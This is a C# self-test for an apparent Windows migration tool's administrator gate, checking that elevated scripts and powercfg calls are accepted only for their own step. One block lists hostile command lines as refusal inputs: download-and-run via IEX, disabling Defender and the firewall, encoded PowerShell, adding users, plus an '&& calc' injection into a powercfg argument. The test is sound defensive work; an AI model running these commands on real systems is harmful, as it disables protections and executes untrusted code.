namespace MoveIt;

// Self-check for Phase 15 (administrator steps): the one door (AdminGate) knows every step, follows the edition table, accepts the real scripts of
// its own step and refuses a script of another step, a hostile addition, a program from another folder or an unknown command line.
// Pure logic, no Windows question, no administrator: it runs on any PC (MoveIt.exe --selftest).
public static partial class SelfTest
{
    static string? AdminGatePhase15Check()
    {
        const long G = 1L << 30;
        string sys = Environment.SystemDirectory;
        const string exe = @"C:\Program Files\WindowsApps\MoveIt_2.0.1.0_x64__abc\MoveIt.exe";
        const string pipe = "moveit-disk-0123456789abcdef0123456789abcdef";

        // ---- every step is in the list and follows the edition table ----
        foreach (AdminOp op in Enum.GetValues<AdminOp>())
        {
            var f = AdminGate.FeatureOf(op);
            if (f == null) return "an administrator step is not in the list: " + op;
            foreach (bool store in new[] { false, true })
                if (AdminGate.Allowed(op, store) != StoreEdition.Allows(f.Value, store)) return "a step does not follow the edition table: " + op;
        }
        if (!AdminGate.Allowed(AdminOp.HibernationSet, true) || !AdminGate.Allowed(AdminOp.FirewallAllow, true) || !AdminGate.Allowed(AdminOp.FirewallRemove, true)
            || !AdminGate.Allowed(AdminOp.DiskShrink, true) || !AdminGate.Allowed(AdminOp.DiskNewDrive, true)) return "the Store edition lost a step that asks Windows for permission";
        if (AdminGate.Allowed(AdminOp.BulkInstall, true) || AdminGate.Allowed(AdminOp.DriverInstall, true) || AdminGate.Allowed(AdminOp.DriverRestore, true) || AdminGate.Allowed(AdminOp.DriverCleanup, true)) return "the Store edition may start a step that it does not support";
        foreach (AdminOp op in Enum.GetValues<AdminOp>()) if (!AdminGate.Allowed(op, false)) return "the direct build lost a step: " + op;

        // ---- the real scripts are accepted by their own step ----
        string add = FirewallChange.AddScript(exe, false, new[] { "MoveIt" });
        string rem = FirewallChange.RemoveScript(new[] { "Move It (local network)" });
        var s1 = new ShrinkProposal(1, "C", 10 * G, 20 * G);
        string shrink = ShrinkRunner.BuildScript(s1, pipe);
        string drive = PartitionRunner.BuildScript(new NewDriveProposal(1, "C", 100 * G, 100 * G, 100 * G, "E", "OLD-PC", "x", false, 20 * G), pipe, false, "i", "", 20 * G);
        string bulk = BulkEngine.Script(new List<BulkJob> { new BulkJob { Id = "Mozilla.Firefox", Name = "Firefox" } }, BulkMode.Silent, "MoveIt-bulk-00000000000000000000000000000000");
        foreach (var (op, script) in new[] { (AdminOp.FirewallAllow, add), (AdminOp.FirewallRemove, rem), (AdminOp.DiskShrink, shrink), (AdminOp.DiskNewDrive, drive), (AdminOp.BulkInstall, bulk) })
            if (AdminGate.Refusal(op, script, false) is string why) return "a real script was refused for " + op + ": " + why;

        // ---- a script is not accepted for another step ----
        if (AdminGate.Refusal(AdminOp.FirewallAllow, rem, false) == null) return "a removal script was accepted as an allow step";
        if (AdminGate.Refusal(AdminOp.FirewallRemove, add, false) == null) return "an allow script was accepted as a removal step";
        if (AdminGate.Refusal(AdminOp.DiskNewDrive, shrink, false) == null) return "a shrink script was accepted as a new drive step";
        if (AdminGate.Refusal(AdminOp.DiskShrink, drive, false) == null) return "a new drive script was accepted as a shrink step";
        if (AdminGate.Refusal(AdminOp.BulkInstall, add, false) == null || AdminGate.Refusal(AdminOp.DriverCleanup, bulk, false) == null) return "a script was accepted for a step it does not belong to";
        if (AdminGate.Refusal(AdminOp.FirewallRemove, add, true) == null || AdminGate.Refusal(AdminOp.BulkInstall, bulk, true) == null) return "the Store edition accepted a script that its table does not allow";

        // ---- a hostile addition is refused, a harmless look-alike is not ----
        foreach (var extra in new[]
        {
            "Invoke-Expression $x", "IEX (New-Object Net.WebClient).DownloadString('http://x')", "iex($x)", "Invoke-WebRequest http://x -OutFile y", "netsh advfirewall set allprofiles state off",
            "Set-NetFirewallProfile -Enabled False", "Set-MpPreference -DisableRealtimeMonitoring $true", "bcdedit /set x y", "reg add HKLM\\x /v y", "sc.exe stop WinDefend",
            "Set-ExecutionPolicy Unrestricted", "powershell -EncodedCommand AAAA", "Stop-Service WinDefend", "schtasks /create /tn x", "net user x y /add",
        })
            if (AdminGate.Refusal(AdminOp.FirewallRemove, rem + "\n" + extra, false) == null) return "a hostile addition was accepted: " + extra;
        if (AdminGate.Refusal(AdminOp.FirewallRemove, rem + "\n$p='C:\\Program Files\\iexplore\\a.exe'; $q='C:\\tools\\iex\\a'", false) != null) return "a harmless path was refused";

        // ---- empty or too long ----
        if (AdminGate.Refusal(AdminOp.FirewallRemove, "", false) == null || AdminGate.Refusal(AdminOp.FirewallRemove, "   ", false) == null) return "an empty script was accepted";
        if (AdminGate.Refusal(AdminOp.FirewallRemove, rem + new string('a', 40000), false) == null) return "a script that does not fit one command line was accepted";

        // ---- the program step (powercfg) ----
        string pc = Path.Combine(sys, "powercfg.exe");
        if (AdminGate.Refusal(AdminOp.HibernationSet, pc, "/hibernate on", false, sys) != null || AdminGate.Refusal(AdminOp.HibernationSet, pc.ToUpperInvariant(), "/hibernate off", false, sys) != null) return "powercfg from System32 was refused";
        if (AdminGate.Refusal(AdminOp.HibernationSet, pc, "/hibernate on && calc", false, sys) == null || AdminGate.Refusal(AdminOp.HibernationSet, pc, "/h", false, sys) == null || AdminGate.Refusal(AdminOp.HibernationSet, pc, "", false, sys) == null) return "an unknown powercfg command line was accepted";
        if (AdminGate.Refusal(AdminOp.HibernationSet, Path.Combine(sys, "cmd.exe"), "/hibernate on", false, sys) == null) return "another program was accepted for the hibernation step";
        if (AdminGate.Refusal(AdminOp.HibernationSet, @"C:\Users\x\Downloads\powercfg.exe", "/hibernate on", false, sys) == null || AdminGate.Refusal(AdminOp.HibernationSet, "powercfg.exe", "/hibernate on", false, sys) == null) return "a powercfg from another folder was accepted";
        if (AdminGate.Refusal(AdminOp.HibernationSet, pc, "/hibernate on", true, sys) != null) return "the Store edition lost hibernation";
        if (AdminGate.Refusal(AdminOp.HibernationSet, add, false) == null || AdminGate.Refusal(AdminOp.FirewallAllow, pc, "/hibernate on", false, sys) == null) return "a script step accepted a program, or the other way round";

        // ---- PowerShell is started by its full path ----
        string ps = ElevatedPs.PowerShellPath;
        if (!Path.IsPathRooted(ps) || !ps.StartsWith(sys, StringComparison.OrdinalIgnoreCase) || !ps.EndsWith(@"WindowsPowerShell\v1.0\powershell.exe", StringComparison.OrdinalIgnoreCase)) return "PowerShell is not started by its full System32 path";
        if (!string.Equals(ElevatedPs.Start("exit 0").FileName, ps, StringComparison.OrdinalIgnoreCase)) return "the administrator script does not start PowerShell by its full path";
        return null;
    }
}
